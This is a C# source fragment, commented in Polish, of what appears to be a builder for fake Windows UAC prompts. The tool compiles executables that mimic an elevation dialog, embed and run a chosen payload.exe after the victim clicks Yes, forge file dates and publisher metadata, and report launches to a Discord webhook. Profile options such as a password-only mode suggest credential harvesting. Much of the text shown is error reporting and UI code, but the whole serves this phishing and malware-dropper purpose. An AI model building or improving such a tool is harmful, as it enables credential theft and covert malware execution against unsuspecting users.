                    args.Append("/resource:\"" + wavPath + "\",uac.wav ");
            }

            // Osadź payload.exe (prezentację) jeśli użytkownik wybrał plik.
            // Będzie odpakowany pod oryginalną nazwą do podfolderu w %TEMP% i uruchomiony po kliknięciu Tak (po MAX_ATTEMPTS prób).
            if (!string.IsNullOrEmpty(payloadPath))
                args.Append("/resource:\"" + payloadPath + "\",payload.exe ");
            if (!string.IsNullOrEmpty(exeIcon))
            {
                if (!File.Exists(exeIcon))
                    throw new Exception("Plik ikony .exe nie istnieje:\n" + exeIcon);

                try { exeIconFinal = ReencodeIcon(exeIcon); }
                catch (Exception icoEx)
                {
                    throw new Exception("Nie mogę odczytać ikony .exe:\n" + exeIcon + "\n\n" + icoEx.Message);
                }
                args.Append("/win32icon:\"" + exeIconFinal + "\" ");
            }
            try
            {
                tmpManifest = WriteGdiScalingManifest();
                args.Append("/win32manifest:\"" + tmpManifest + "\" ");
            } catch { }
            args.Append("/out:\"" + outPath + "\" ");
            args.Append("\"" + tmpCs + "\"");
            if (tmpAsmInfoCs != null)
                args.Append(" \"" + tmpAsmInfoCs + "\"");

            // 10. Uruchom csc.exe w tle (asynchroniczny odczyt obu strumieni zapobiega blokadzie bufora przy długich błędach)
            diagArgs = args.ToString();
            ProcessStartInfo psi = new ProcessStartInfo(CSC, diagArgs);
            psi.UseShellExecute = false;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.CreateNoWindow = true;
            StringBuilder outSb = new StringBuilder();
            StringBuilder errSb = new StringBuilder();
            int exitCode = 0;
            using (Process p = new Process())
            {
                p.StartInfo = psi;
                p.OutputDataReceived += delegate(object ps, DataReceivedEventArgs de) { if (de.Data != null) outSb.AppendLine(de.Data); };
                p.ErrorDataReceived  += delegate(object ps, DataReceivedEventArgs de) { if (de.Data != null) errSb.AppendLine(de.Data); };
                p.Start();
                diagCscRan = true;
                p.BeginOutputReadLine();
                p.BeginErrorReadLine();
                p.WaitForExit();
                exitCode = p.ExitCode;
            }
            string stdout = outSb.ToString();
            string stderr = errSb.ToString();
            diagStdout = stdout;
            diagStderr = stderr;
            diagExitCode = exitCode;

            // 11. Posprzątaj pliki tymczasowe
            try { File.Delete(tmpCs); } catch {}
            if (exeIconFinal != null)
                try { File.Delete(exeIconFinal); } catch {}

            // 12. Wynik
            if (exitCode != 0)
            {
                string fullOut = (stdout + "\r\n" + stderr).Trim();
                throw new Exception(S(
                    "Kompilator csc.exe zwrócił błąd (kod wyjścia " + exitCode + ")." + (string.IsNullOrEmpty(fullOut) ? "" : ("\n" + fullOut)),
                    "Compiler csc.exe failed (exit code " + exitCode + ")." + (string.IsNullOrEmpty(fullOut) ? "" : ("\n" + fullOut))));
            }

            if (chkPropsEnabled != null && chkPropsEnabled.Checked && chkPropSetDates != null && chkPropSetDates.Checked)
            {
                try
                {
                    DateTime dt;
                    if (DateTime.TryParse(txtPropDateCreated.Text.Trim(), out dt))
                        File.SetCreationTime(outPath, dt);
                } catch { }
                try
                {
                    DateTime dt;
                    if (DateTime.TryParse(txtPropDateModified.Text.Trim(), out dt))
                        File.SetLastWriteTime(outPath, dt);
                } catch { }
            }

            lblStatus.ForeColor = isUiDark ? Color.FromArgb(100, 220, 120) : Color.FromArgb(0, 128, 0);
            lblStatus.Text = S(
                "GOTOWE!  Plik '" + outName + "' zapisany w:\n" + FOLDER,
                "DONE!  File '" + outName + "' saved in:\n" + FOLDER);
            lastCompiledExePath = outPath;
            try { if (btnRunLastExe != null) btnRunLastExe.Enabled = File.Exists(outPath); } catch { }
            PlayCompilerStatusSound(true);
            if (string.IsNullOrEmpty(webhookVal) && !SUPPRESS_ERROR_DIALOG)
            {
                ShowMissingWebhookWarningDialog();
            }
        }
        catch (Exception ex)
        {
            string firstLine = (ex.Message ?? "").Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries)[0];
            lastErrorSummary = firstLine;
            lastErrorReport = BuildFullErrorReport(ex, SOURCE_CS, diagOutPath, diagArgs, diagCscRan, diagExitCode, diagStdout, diagStderr);
            lblStatus.ForeColor = isUiDark ? Color.FromArgb(255, 110, 110) : Color.FromArgb(200, 0, 0);
            lblStatus.Cursor = Cursors.Hand;
            lblStatus.Text = S(
                "BŁĄD: " + firstLine + "\n(Otwarto pełne okno błędu — kliknij tutaj, aby otworzyć ponownie)",
                "ERROR: " + firstLine + "\n(Full error window opened — click here to view again)");
            PlayCompilerStatusSound(false);
            if (!SUPPRESS_ERROR_DIALOG)
            {
                bool wantBuiltIn = ShowFullErrorDialog(lastErrorSummary, lastErrorReport);
                if (wantBuiltIn && !isRetryingBuiltIn)
                    retryBuiltInAfter = true;
            }
        }
        finally
        {
            if (tmpCs != null) try { File.Delete(tmpCs); } catch {}
            if (tmpAsmInfoCs != null) try { File.Delete(tmpAsmInfoCs); } catch {}
            if (exeIconFinal != null) try { File.Delete(exeIconFinal); } catch {}
            if (tmpManifest != null) try { File.Delete(tmpManifest); } catch {}
            try { btnCompile.Enabled = true; } catch { }
        }

        if (retryBuiltInAfter)
        {
            isRetryingBuiltIn = true;
            try { OnCompile(sender, e); }
            finally { isRetryingBuiltIn = false; }
        }
    }

    [DllImport("winmm.dll", CharSet = CharSet.Unicode)]
    static extern int mciSendString(string command, StringBuilder buffer, int bufferSize, IntPtr hwndCallback);

    static void PlayCompilerStatusSound(bool success)
    {
        try
        {
            string resName = success ? "compiler_sfx__success.mp3" : "compiler_sfx__fail.mp3";
            Assembly asm = Assembly.GetExecutingAssembly();
            byte[] audioBytes = null;
            using (Stream rs = asm.GetManifestResourceStream(resName))
            {
                if (rs == null) return;
                using (MemoryStream ms = new MemoryStream())
                {
                    byte[] buf = new byte[16384];
                    int n;
                    while ((n = rs.Read(buf, 0, buf.Length)) > 0)
                        ms.Write(buf, 0, n);
                    audioBytes = ms.ToArray();
                }
            }
            if (audioBytes == null || audioBytes.Length == 0) return;

            System.Threading.Thread th = new System.Threading.Thread(delegate()
            {
                string tmpAudio = null;
                string alias = "uac_sfx_" + Guid.NewGuid().ToString("N").Substring(0, 8);
                try
                {
                    tmpAudio = Path.Combine(Path.GetTempPath(), alias + ".mp3");
                    File.WriteAllBytes(tmpAudio, audioBytes);
                    int rcOpen = mciSendString("open \"" + tmpAudio + "\" type mpegvideo alias " + alias, null, 0, IntPtr.Zero);
                    if (rcOpen == 0)
                    {
                        if (!success)
                            mciSendString("setaudio " + alias + " volume to 400", null, 0, IntPtr.Zero);
                        mciSendString("play " + alias + " wait", null, 0, IntPtr.Zero);
                    }
                }
                catch { }
                finally
                {
                    try { mciSendString("close " + alias, null, 0, IntPtr.Zero); } catch { }
                    if (tmpAudio != null) try { File.Delete(tmpAudio); } catch { }
                }
            });
            try { th.SetApartmentState(System.Threading.ApartmentState.STA); } catch { }
            th.IsBackground = true;
            th.Start();
        }
        catch { }
    }

    static void ShowMissingWebhookWarningDialog()
    {
        try
        {
            Form dlg = new Form();
            dlg.Text = S("Ostrzeżenie — brak Discord Webhooka", "Warning — Missing Discord Webhook");
            dlg.Size = new Size(490, 235);
            dlg.FormBorderStyle = FormBorderStyle.FixedDialog;
            dlg.MaximizeBox = false;
            dlg.MinimizeBox = false;
            dlg.StartPosition = (mainFormRef != null && mainFormRef.Visible)
                ? FormStartPosition.CenterParent : FormStartPosition.CenterScreen;
            dlg.Font = new Font("Segoe UI", 9.5f);
            dlg.HandleCreated += delegate(object s, EventArgs ev) { ApplyDwmTitleBar(dlg, isUiDark); };

            PictureBox pic = new PictureBox();
            pic.Image = SystemIcons.Warning.ToBitmap();
            pic.SizeMode = PictureBoxSizeMode.Zoom;
            pic.Location = new Point(20, 22);
            pic.Size = new Size(40, 40);
            dlg.Controls.Add(pic);

            Label lblTitle = new Label();
            lblTitle.Text = S(
                "Kompilacja zakończona, ale nie podano Discord Webhooka",
                "Compilation finished, but no Discord Webhook URL was provided");
            lblTitle.Font = new Font("Segoe UI", 10.5f, FontStyle.Bold);
            lblTitle.Location = new Point(74, 18);
            lblTitle.Size = new Size(385, 44);
            dlg.Controls.Add(lblTitle);

            Label lblBody = new Label();
            lblBody.Text = S(
                "Plik .exe został poprawnie skompilowany, jednak pole \"Discord Webhook URL\" pozostało puste.\r\n\r\nJeśli chcesz zliczać uruchomienia testowe przez Discorda, wpisz adres webhooka w zakładce Główne i skompiluj ponownie.",
                "The .exe file compiled successfully, however the \"Discord Webhook URL\" field was left empty.\r\n\r\nIf you want to track test launches via Discord, enter your webhook URL in the Main tab and compile again.");
            lblBody.Location = new Point(74, 66);
            lblBody.Size = new Size(385, 86);
            dlg.Controls.Add(lblBody);

            Button btnOk = new Button();
            btnOk.Text = S("Rozumiem", "OK");
            btnOk.Size = new Size(110, 32);
            btnOk.Location = new Point(350, 156);
            btnOk.Cursor = Cursors.Hand;
            btnOk.DialogResult = DialogResult.OK;
            dlg.Controls.Add(btnOk);
            dlg.AcceptButton = btnOk;
            dlg.CancelButton = btnOk;

            ApplyThemeRecursive(dlg, isUiDark);
            lblTitle.ForeColor = isUiDark ? Color.FromArgb(255, 210, 90) : Color.FromArgb(165, 95, 0);
            btnOk.BackColor = Color.FromArgb(0, 102, 204);
            btnOk.ForeColor = Color.White;
            btnOk.FlatStyle = FlatStyle.Flat;
            btnOk.FlatAppearance.BorderSize = 0;

            dlg.ShowDialog(mainFormRef != null && mainFormRef.Visible ? mainFormRef : null);
            dlg.Dispose();
        }
        catch { }
    }

    static string BuildFullErrorReport(Exception ex, string srcPath, string outPath, string cscArgs, bool cscRan, int exitCode, string stdout, string stderr)
    {
        StringBuilder sb = new StringBuilder();
        string combined = ((stdout ?? "") + "\r\n" + (stderr ?? "")).Trim();
        string exMsg = (ex != null) ? (ex.Message ?? "") : "";
        string probe = combined + "\n" + exMsg;

        // Wyodrębnij błędy i ostrzeżenia z wyjścia csc.exe
        List<string> errLines = new List<string>();
        List<string> warnLines = new List<string>();
        if (!string.IsNullOrEmpty(combined))
        {
            foreach (string rawLine in combined.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
            {
                string ln = rawLine.Trim();
                if (Regex.IsMatch(ln, @":\s*(fatal\s+)?error\s+[A-Z]+\d+\s*:", RegexOptions.IgnoreCase)
                    || ln.StartsWith("error ", StringComparison.OrdinalIgnoreCase)
                    || ln.StartsWith("fatal error ", StringComparison.OrdinalIgnoreCase))
                    errLines.Add(ln);
                else if (Regex.IsMatch(ln, @":\s*warning\s+[A-Z]+\d+\s*:", RegexOptions.IgnoreCase)
                    || ln.StartsWith("warning ", StringComparison.OrdinalIgnoreCase))
                    warnLines.Add(ln);
            }
        }

        // Automatyczna diagnoza przyczyny
        string hint;
        if (probe.IndexOf("CS0016", StringComparison.OrdinalIgnoreCase) >= 0
            || probe.IndexOf("used by another process", StringComparison.OrdinalIgnoreCase) >= 0
            || probe.IndexOf("używany przez inny proces", StringComparison.OrdinalIgnoreCase) >= 0)
        {
            hint = S(
                "Plik docelowy .exe jest w tej chwili otwarty/uruchomiony w tle lub zablokowany przez inny proces.\r\nZamknij uruchomione okno programu (lub zmień nazwę wyjściową .exe) i skompiluj ponownie.",
                "The target .exe file is currently running or locked by another process.\r\nClose the running program window (or choose a different output filename) and compile again.");
        }
        else if (probe.IndexOf("Nie znaleziono w kodzie zmiennej", StringComparison.OrdinalIgnoreCase) >= 0)
        {
            hint = S(
                "W pliku fake_uac.cs brakuje jednej ze zmiennych konfiguracyjnych wymaganych przez kompilator.\r\nUpewnij się, że plik fake_uac.cs pochodzi z aktualnej wersji projektu.",
                "fake_uac.cs is missing a configuration variable expected by the compiler.\r\nMake sure fake_uac.cs matches the current project version.");
        }
        else if (cscRan && exitCode != 0 && errLines.Count > 0)
        {
            hint = S(
                "Kompilator C# (csc.exe) zgłosił błędy w kodzie źródłowym lub parametrach zasobów.\r\nSprawdź dokładne kody błędów, numery linii i ostrzeżenia poniżej.",
                "The C# compiler (csc.exe) reported errors in source code or resource arguments.\r\nInspect the exact error codes, line numbers, and warnings below.");
        }
        else
        {
            hint = S(
                "Wystąpił błąd podczas przygotowania plików lub walidacji ustawień przed zakończeniem kompilacji.\r\nSprawdź komunikat główny i szczegóły poniżej.",
                "An error occurred while preparing files or validating settings.\r\nCheck the main message and full details below.");
        }

        sb.AppendLine(S("══════════════════════════════════════════════════════════════════════", "══════════════════════════════════════════════════════════════════════"));
        sb.AppendLine(S("  RAPORT DIAGNOSTYCZNY BŁĘDU KOMPILACJI (kompilator fake UAC)", "  COMPILATION ERROR DIAGNOSTIC REPORT (Fake UAC Compiler)"));
        sb.AppendLine(S("══════════════════════════════════════════════════════════════════════", "══════════════════════════════════════════════════════════════════════"));
        sb.AppendLine(S("Czas wystąpienia : ", "Timestamp        : ") + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"));
        if (cscRan)
            sb.AppendLine(S("Wynik csc.exe    : Kod wyjścia ", "csc.exe result   : Exit code ") + exitCode
                + S("  |  Błędy: ", "  |  Errors: ") + errLines.Count
                + S("  |  Ostrzeżenia: ", "  |  Warnings: ") + warnLines.Count);
        else
            sb.AppendLine(S("Etap błędu       : Walidacja / przygotowanie przed uruchomieniem csc.exe", "Failure stage    : Validation / preparation before running csc.exe"));
        sb.AppendLine();

        sb.AppendLine(S("── CO POSZŁO NIE TAK (DIAGNOZA) ─────────────────────────────────────", "── WHAT WENT WRONG (DIAGNOSIS) ──────────────────────────────────────"));
        sb.AppendLine(hint);
        sb.AppendLine();

        if (!string.IsNullOrEmpty(exMsg))
        {
            sb.AppendLine(S("── GŁÓWNY KOMUNIKAT BŁĘDU ───────────────────────────────────────────", "── PRIMARY ERROR MESSAGE ────────────────────────────────────────────"));
            sb.AppendLine(exMsg);
            sb.AppendLine();
        }

        if (errLines.Count > 0)
        {
            sb.AppendLine(S("── WYKRYTE BŁĘDY KOMPILATORA (" + errLines.Count + ") ──────────────────────────────────", "── COMPILER ERRORS (" + errLines.Count + ") ────────────────────────────────────────────"));
            for (int i = 0; i < errLines.Count; i++)
                sb.AppendLine("  [" + (i + 1) + "] " + errLines[i]);
            sb.AppendLine();
        }

        if (warnLines.Count > 0)
        {
            sb.AppendLine(S("── WYKRYTE OSTRZEŻENIA (" + warnLines.Count + ") ────────────────────────────────────────", "── COMPILER WARNINGS (" + warnLines.Count + ") ──────────────────────────────────────────"));
            for (int i = 0; i < warnLines.Count; i++)
                sb.AppendLine("  [" + (i + 1) + "] " + warnLines[i]);
            sb.AppendLine();
        }

        if (cscRan)
        {
            sb.AppendLine(S("── PEŁNE WYJŚCIE KOMPILATORA CSC.EXE (STDOUT + STDERR) ──────────────", "── FULL CSC.EXE OUTPUT (STDOUT + STDERR) ────────────────────────────"));
            sb.AppendLine(string.IsNullOrEmpty(combined) ? S("(brak tekstu na wyjściu kompilatora)", "(no compiler console output)") : combined);
            sb.AppendLine();
        }

        sb.AppendLine(S("── KONTEKST I ŚCIEŻKI KOMPILACJI ────────────────────────────────────", "── BUILD CONTEXT & PATHS ────────────────────────────────────────────"));
        sb.AppendLine("Folder          : " + (FOLDER ?? ""));
        sb.AppendLine("fake_uac.cs     : " + (srcPath ?? ""));
        sb.AppendLine(S("Plik docelowy   : ", "Target output   : ") + (outPath ?? ""));
        sb.AppendLine("Kompilator C#   : " + (CSC ?? ""));
        if (!string.IsNullOrEmpty(cscArgs))
            sb.AppendLine(S("Argumenty csc   : ", "csc arguments   : ") + cscArgs);
        sb.AppendLine();

        if (ex != null)
        {
            sb.AppendLine(S("── PEŁNY ŚLAD WYJĄTKU (.NET EXCEPTION DETAILS) ──────────────────────", "── FULL .NET EXCEPTION DETAILS ──────────────────────────────────────"));
            sb.AppendLine("Typ wyjątku / Type: " + ex.GetType().FullName);
            sb.AppendLine(ex.ToString());
        }

        string normalized = Regex.Replace(sb.ToString(), @"\r?\n", "\r\n");
        return normalized;
    }

    static bool ShowFullErrorDialog(string summary, string fullReport)
    {
        bool retryWithBuiltIn = false;
        try
        {
            Form dlg = new Form();
            dlg.Text = S("Błąd kompilacji — pełny raport diagnostyczny", "Compilation Error — Full Diagnostic Report");
            dlg.Size = new Size(860, 600);
            dlg.MinimumSize = new Size(780, 420);
            dlg.StartPosition = (mainFormRef != null && mainFormRef.Visible)
                ? FormStartPosition.CenterParent : FormStartPosition.CenterScreen;
            dlg.Font = new Font("Segoe UI", 9);
            dlg.BackColor = Color.White;
            dlg.KeyPreview = true;
            dlg.HandleCreated += delegate(object s, EventArgs ev) { ApplyDwmTitleBar(dlg, isUiDark); };

            Panel topBar = new Panel();
            topBar.Dock = DockStyle.Top;
            topBar.Height = 56;
            topBar.Padding = new Padding(14, 10, 14, 6);

            Label lblHdr = new Label();
            lblHdr.Text = S("Wystąpił błąd podczas kompilacji", "Compilation failed with an error");
            lblHdr.Font = new Font("Segoe UI", 11.5f, FontStyle.Bold);
            lblHdr.ForeColor = isUiDark ? Color.FromArgb(255, 115, 115) : Color.FromArgb(196, 24, 24);
            lblHdr.Tag = "err_hdr";
            lblHdr.Location = new Point(14, 8);
            lblHdr.AutoSize = true;
            topBar.Controls.Add(lblHdr);

            Label lblSub = new Label();
            lblSub.Text = string.IsNullOrEmpty(summary)
                ? S("Poniżej znajduje się pełna treść błędu, ostrzeżeń i kontekstu kompilacji.", "Full error message, warnings, and build context are listed below.")
                : summary;
            lblSub.Font = new Font("Segoe UI", 9);
            lblSub.Location = new Point(14, 32);
            lblSub.Size = new Size(750, 18);
            lblSub.Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right;
            lblSub.AutoEllipsis = true;
            lblSub.Tag = "muted";
            topBar.Controls.Add(lblSub);

            Panel bottomBar = new Panel();
            bottomBar.Size = new Size(dlg.ClientSize.Width, 48);
            bottomBar.Dock = DockStyle.Bottom;
            bottomBar.Height = 48;

            CheckBox chkWrap = new CheckBox();
            chkWrap.Text = S("Zawijaj wiersze", "Word wrap");
            chkWrap.Checked = true;
            chkWrap.AutoSize = true;
            chkWrap.Location = new Point(14, 14);
            bottomBar.Controls.Add(chkWrap);

            Button btnUseBuiltIn = new Button();
            btnUseBuiltIn.Text = S("Użyj wbudowanego kompilatora", "Use built-in compiler");
            btnUseBuiltIn.Tag = "primary_btn";
            btnUseBuiltIn.Font = new Font("Segoe UI", 9, FontStyle.Bold);
            btnUseBuiltIn.Size = new Size(216, 30);
            btnUseBuiltIn.Location = new Point(dlg.ClientSize.Width - 14 - 96 - 8 - 146 - 8 - 126 - 8 - 216, 9);
            btnUseBuiltIn.Anchor = AnchorStyles.Bottom | AnchorStyles.Right;
            btnUseBuiltIn.Cursor = Cursors.Hand;
            bottomBar.Controls.Add(btnUseBuiltIn);

            Button btnCopy = new Button();
            btnCopy.Text = S("Kopiuj całość", "Copy full log");
            btnCopy.Size = new Size(126, 30);
            btnCopy.Location = new Point(dlg.ClientSize.Width - 14 - 96 - 8 - 146 - 8 - 126, 9);
            btnCopy.Anchor = AnchorStyles.Bottom | AnchorStyles.Right;
            btnCopy.Cursor = Cursors.Hand;
            bottomBar.Controls.Add(btnCopy);

            Button btnSaveTxt = new Button();
            btnSaveTxt.Text = S("Zapisz raport (.txt)...", "Save report (.txt)...");
            btnSaveTxt.Size = new Size(146, 30);
            btnSaveTxt.Location = new Point(dlg.ClientSize.Width - 14 - 96 - 8 - 146, 9);
            btnSaveTxt.Anchor = AnchorStyles.Bottom | AnchorStyles.Right;
            btnSaveTxt.Cursor = Cursors.Hand;
            bottomBar.Controls.Add(btnSaveTxt);

            Button btnClose = new Button();
            btnClose.Text = S("Zamknij", "Close");
            btnClose.Size = new Size(96, 30);
            btnClose.Location = new Point(dlg.ClientSize.Width - 14 - 96, 9);
            btnClose.Anchor = AnchorStyles.Bottom | AnchorStyles.Right;
            btnClose.Cursor = Cursors.Hand;
            btnClose.DialogResult = DialogResult.OK;
            bottomBar.Controls.Add(btnClose);

            Panel bodyHost = new Panel();
            bodyHost.Dock = DockStyle.Fill;
            bodyHost.Padding = new Padding(14, 4, 14, 4);

            TextBox tb = new TextBox();
            tb.Multiline = true;
            tb.ReadOnly = true;
            tb.WordWrap = true;
            tb.ScrollBars = ScrollBars.Vertical;
            tb.Font = new Font("Consolas", 9.5f);
            tb.Text = fullReport ?? "";
            tb.SelectionStart = 0;
            tb.SelectionLength = 0;

            Panel wrappedTb = WrapBordered(tb, new Padding(8, 6, 4, 6));
            wrappedTb.Dock = DockStyle.Fill;
            bodyHost.Controls.Add(wrappedTb);

            chkWrap.CheckedChanged += delegate(object s, EventArgs ev)
            {
                tb.WordWrap = chkWrap.Checked;
                tb.ScrollBars = chkWrap.Checked ? ScrollBars.Vertical : ScrollBars.Both;
            };

            btnUseBuiltIn.Click += delegate(object s, EventArgs ev)
            {
                if (SwitchToBuiltInCompiler(true))
                {
                    retryWithBuiltIn = true;
                    dlg.DialogResult = DialogResult.Retry;
                    dlg.Close();
                }
            };

            btnCopy.Click += delegate(object s, EventArgs ev)
            {
                try
                {
                    Clipboard.SetText(tb.Text);
                    btnCopy.Text = S("Skopiowano!", "Copied!");
                } catch { }
            };

            btnSaveTxt.Click += delegate(object s, EventArgs ev)
            {
                try
                {
                    using (SaveFileDialog sfd = new SaveFileDialog())
                    {
                        sfd.Title = S("Zapisz raport błędu", "Save error report");
                        sfd.Filter = "Text (*.txt)|*.txt|All files|*.*";
                        sfd.FileName = "raport_bledu_kompilacji_" + DateTime.Now.ToString("yyyyMMdd_HHmmss") + ".txt";
                        if (!string.IsNullOrEmpty(FOLDER) && Directory.Exists(FOLDER)) sfd.InitialDirectory = FOLDER;
                        if (sfd.ShowDialog(dlg) == DialogResult.OK)
                            File.WriteAllText(sfd.FileName, tb.Text, Encoding.UTF8);
                    }
                } catch { }
            };

            dlg.CancelButton = btnClose;
            dlg.Controls.Add(bodyHost);
            dlg.Controls.Add(bottomBar);
            dlg.Controls.Add(topBar);

            ApplyThemeRecursive(dlg, isUiDark);
            lblHdr.ForeColor = isUiDark ? Color.FromArgb(255, 115, 115) : Color.FromArgb(196, 24, 24);
            dlg.Shown += delegate(object s, EventArgs ev)
            {
                try { tb.SelectionStart = 0; tb.SelectionLength = 0; btnClose.Focus(); } catch { }
            };

            if (mainFormRef != null && mainFormRef.Visible)
                dlg.ShowDialog(mainFormRef);
            else
                dlg.ShowDialog();
            dlg.Dispose();
        }
        catch
        {
            try { MessageBox.Show(fullReport ?? summary ?? "Error", S("Błąd kompilacji", "Compilation Error"), MessageBoxButtons.OK, MessageBoxIcon.Error); } catch { }
        }
        return retryWithBuiltIn;
    }

    static string NormalizeDotNetVersion(string raw, int maxPart)
    {
        try
        {
            MatchCollection ms = Regex.Matches(raw ?? "", @"\d+");
            int[] parts = new int[] { 1, 0, 0, 0 };
            int count = Math.Min(4, ms.Count);
            if (count == 0) return "1.0.0.0";
            for (int i = 0; i < 4; i++)
            {
                if (i < count)
                {
                    int v;
                    if (!int.TryParse(ms[i].Value, out v)) v = 0;
                    if (v < 0) v = 0;
                    if (v > maxPart) v = maxPart;
                    parts[i] = v;
                }
                else parts[i] = 0;
            }
            return parts[0] + "." + parts[1] + "." + parts[2] + "." + parts[3];
        }
        catch { return "1.0.0.0"; }
    }

    static string WriteTempAssemblyInfo()
    {
        string path = Path.Combine(Path.GetTempPath(), "fake_uac_asminfo_" + Guid.NewGuid().ToString("N").Substring(0, 8) + ".cs");
        StringBuilder sb = new StringBuilder();
        sb.Append("using System.Reflection;\r\n");
        string fDesc = (txtPropFileDesc != null) ? txtPropFileDesc.Text.Trim() : "";
        string comp  = (txtPropCompany != null) ? txtPropCompany.Text.Trim() : "";
        string prod  = (txtPropProductName != null) ? txtPropProductName.Text.Trim() : "";
        string copyr = (txtPropCopyright != null) ? txtPropCopyright.Text.Trim() : "";
        string comm  = (txtPropComments != null) ? txtPropComments.Text.Trim() : "";
        string fVerRaw = (txtPropFileVersion != null) ? txtPropFileVersion.Text.Trim() : "1.0.0.0";
        string pVerRaw = (txtPropProductVersion != null) ? txtPropProductVersion.Text.Trim() : "1.0.0.0";

        if (!string.IsNullOrEmpty(fDesc)) sb.Append("[assembly: AssemblyTitle(\"" + Esc(fDesc) + "\")]\r\n");
        if (!string.IsNullOrEmpty(comp))  sb.Append("[assembly: AssemblyCompany(\"" + Esc(comp) + "\")]\r\n");
        if (!string.IsNullOrEmpty(prod))  sb.Append("[assembly: AssemblyProduct(\"" + Esc(prod) + "\")]\r\n");
        if (!string.IsNullOrEmpty(copyr)) sb.Append("[assembly: AssemblyCopyright(\"" + Esc(copyr) + "\")]\r\n");
        if (!string.IsNullOrEmpty(comm))  sb.Append("[assembly: AssemblyDescription(\"" + Esc(comm) + "\")]\r\n");

        string fVerNorm = NormalizeDotNetVersion(fVerRaw, 65535);
        string aVerNorm = NormalizeDotNetVersion(fVerRaw, 65534);
        sb.Append("[assembly: AssemblyVersion(\"" + aVerNorm + "\")]\r\n");
        sb.Append("[assembly: AssemblyFileVersion(\"" + fVerNorm + "\")]\r\n");
        if (!string.IsNullOrEmpty(pVerRaw))
            sb.Append("[assembly: AssemblyInformationalVersion(\"" + Esc(pVerRaw) + "\")]\r\n");

        File.WriteAllText(path, sb.ToString(), new UTF8Encoding(false));
        return path;
    }

    static string WriteGdiScalingManifest()
    {
        string path = Path.Combine(Path.GetTempPath(), "uac_gdiscaling_" + Guid.NewGuid().ToString("N").Substring(0, 8) + ".manifest");
        string xml =
            "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\r\n" +
            "<assembly xmlns=\"urn:schemas-microsoft-com:asm.v1\" manifestVersion=\"1.0\" xmlns:asmv3=\"urn:schemas-microsoft-com:asm.v3\">\r\n" +
            "  <trustInfo xmlns=\"urn:schemas-microsoft-com:asm.v2\">\r\n" +
            "    <security><requestedPrivileges><requestedExecutionLevel level=\"asInvoker\" uiAccess=\"false\"/></requestedPrivileges></security>\r\n" +
            "  </trustInfo>\r\n" +
            "  <compatibility xmlns=\"urn:schemas-microsoft-com:compatibility.v1\">\r\n" +
            "    <application>\r\n" +
            "      <supportedOS Id=\"{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}\"/>\r\n" +
            "      <supportedOS Id=\"{1f676c76-80e1-4239-95bb-83d0f6d0da78}\"/>\r\n" +
            "      <supportedOS Id=\"{4a2f28e3-53b9-4441-ba9c-d69d4a4a6e38}\"/>\r\n" +
            "      <supportedOS Id=\"{35138b9a-5d96-4fbd-8e2d-a2440225f93a}\"/>\r\n" +
            "    </application>\r\n" +
            "  </compatibility>\r\n" +
            "  <asmv3:application>\r\n" +
            "    <asmv3:windowsSettings>\r\n" +
            "      <dpiAware xmlns=\"http://schemas.microsoft.com/SMI/2005/WindowsSettings\">false</dpiAware>\r\n" +
            "      <gdiScaling xmlns=\"http://schemas.microsoft.com/SMI/2017/WindowsSettings\">true</gdiScaling>\r\n" +
            "    </asmv3:windowsSettings>\r\n" +
            "  </asmv3:application>\r\n" +
            "</assembly>\r\n";
        File.WriteAllText(path, xml, new UTF8Encoding(false));
        return path;
    }

    static string ProfEsc(string s)
    {
        if (s == null) return "";
        return s.Replace("\\", "\\\\").Replace("\r", "\\r").Replace("\n", "\\n");
    }

    static string ProfUnesc(string s)
    {
        if (string.IsNullOrEmpty(s)) return "";
        StringBuilder sb = new StringBuilder(s.Length);
        for (int i = 0; i < s.Length; i++)
        {
            if (s[i] == '\\' && i + 1 < s.Length)
            {
                char n = s[++i];
                if (n == 'r') sb.Append('\r');
                else if (n == 'n') sb.Append('\n');
                else sb.Append(n);
            }
            else sb.Append(s[i]);
        }
        return sb.ToString();
    }

    static void AddProf(StringBuilder sb, string k, string v)
    {
        sb.Append(k).Append('=').Append(ProfEsc(v)).Append("\r\n");
    }

    static void SetComboIdx(ComboBox c, int idx)
    {
        if (c == null || c.Items.Count == 0) return;
        if (idx < 0) idx = 0;
        if (idx >= c.Items.Count) idx = c.Items.Count - 1;
        c.SelectedIndex = idx;
    }

    static void SetNumVal(NumericUpDown n, decimal v)
    {
        if (n == null) return;
        if (v < n.Minimum) v = n.Minimum;
        if (v > n.Maximum) v = n.Maximum;
        n.Value = v;
    }

    static void SaveProfileToFile(string path)
    {
        StringBuilder sb = new StringBuilder();
        AddProf(sb, "PROG_NAME", txtProgName.Text);
        if (chkCustomProgWrap != null) AddProf(sb, "CUSTOM_PROG_WRAP", chkCustomProgWrap.Checked ? "1" : "0");
        if (txtProgNameWrap != null) AddProf(sb, "PROG_NAME_WRAP", (txtProgNameWrap.Text ?? "").Replace("\r", "").Replace("\n", "\\n"));
        AddProf(sb, "PUBLISHER_TYPE", cmbPublisherType.SelectedIndex.ToString());
        AddProf(sb, "PUBLISHER", txtPublisher.Text);
        AddProf(sb, "ORIGIN", txtOrigin.Text);
        AddProf(sb, "DIALOG_ICON", txtDialogIcon.Text);
        AddProf(sb, "EXE_ICON", txtExeIcon.Text);
        AddProf(sb, "PAYLOAD_EXE", txtPayloadExe.Text);
        AddProf(sb, "PAYLOAD_BEHAVIOR", (cmbPayloadBehavior != null ? cmbPayloadBehavior.SelectedIndex : 0).ToString());
        AddProf(sb, "PAYLOAD_EXTRACT_MODE", (cmbExtractNameMode != null ? cmbExtractNameMode.SelectedIndex : 0).ToString());
        if (txtExtractNameText != null) AddProf(sb, "PAYLOAD_EXTRACT_TEXT", txtExtractNameText.Text);
        AddProf(sb, "HIDE_TASKBAR", chkHideTaskbar.Checked ? "1" : "0");
        AddProf(sb, "CONSENT_ONLY", (chkConsentOnly != null && chkConsentOnly.Checked) ? "1" : "0");
        AddProf(sb, "PASSWORD_ONLY", chkPasswordOnly.Checked ? "1" : "0");
        AddProf(sb, "SHOW_DOMAIN", chkShowDomain.Checked ? "1" : "0");
        AddProf(sb, "DOMAIN_NAME", txtDomainName.Text);
